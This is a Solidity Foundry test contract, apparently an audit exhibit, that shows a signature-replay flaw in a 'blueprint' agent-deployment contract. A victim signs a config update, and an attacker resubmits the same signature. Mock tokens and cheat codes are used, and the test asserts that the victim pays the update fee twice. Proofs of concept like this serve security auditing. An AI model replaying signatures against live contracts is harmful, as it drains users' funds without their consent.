// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L08_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_PK = 0xA11CE;

    string private constant UPDATED_CONFIG = "updatedConfig";
    string private constant SIGNING_SERVER = "app.crestal.network";

    address private victim;
    address private attacker;
    bytes32 private reqId;
    bytes private sig;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() private {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "https://server",
            address(mockToken)
        );
    }

    function _signUpdate() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SIGNING_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _fundVictim();

        _victim(victim);
        _attacker(attacker);
        _protocol(blueprint.feeCollectionWalletAddress());

        _createDeployment();
        _signUpdate();

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, UPDATED_CONFIG, sig
        );

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, UPDATED_CONFIG, sig
        );

        assertEq(
            mockToken.balanceOf(victim),
            victimBefore - 2 * COST,
            "victim was not charged twice by signature replay"
        );
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            feeBefore + 2 * COST,
            "fee wallet did not receive two update fees"
        );
    }
}
